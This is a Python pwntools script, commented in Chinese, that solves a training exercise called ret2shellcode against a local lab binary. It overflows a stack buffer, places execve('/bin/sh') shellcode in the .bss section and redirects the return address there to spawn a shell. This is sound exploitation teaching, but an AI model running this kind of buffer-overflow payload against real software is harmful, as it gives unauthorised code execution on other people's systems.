#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 2：ret2shellcode
#   题目：没有 system。gets 读入后 strncpy(buf2, buf, 100) 把输入拷进 .bss 的 buf2，
#         再把返回地址覆盖成 buf2，就能执行我们写进去的 shellcode。
#   说明：原题依赖老内核的 READ_IMPLIES_EXEC（.bss 也可执行），本机内核 6.18 下
#         buf2 只有 rw-，所以题目源码里加了一行 mprotect 把该页设为 RWX，
#         原版二进制保留为 ret2shellcode_orig 供对照。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2shellcode/ret2shellcode')

OFFSET = 104                          # char buf[100] 在 ebp-0x64，+4 是 saved ebp
buf2 = elf.symbols['buf2']
shellcode = asm(shellcraft.i386.linux.sh())

title("2/8", "ret2shellcode —— 自己做一块可执行内存")
show_checksec(elf)
kv("关键地址", "buf2=%#x（.bss，题目已 mprotect 成 RWX）" % buf2)
kv("溢出偏移", "%d 字节" % OFFSET)

step("生成 shellcode（execve(\"/bin/sh\", 0, 0)，共 %d 字节）" % len(shellcode))
note(shellcode.hex())
note("shellcode 会被 strncpy 拷进 buf2，所以返回地址要写成 buf2")

io = process(elf.path)
io.recvuntil(b'No system for you this time !!!\n')

step("发送 payload：shellcode + 填充到 %d + p32(buf2)" % OFFSET)
io.sendline(shellcode.ljust(OFFSET, b'A') + p32(buf2))

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2shellcode==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
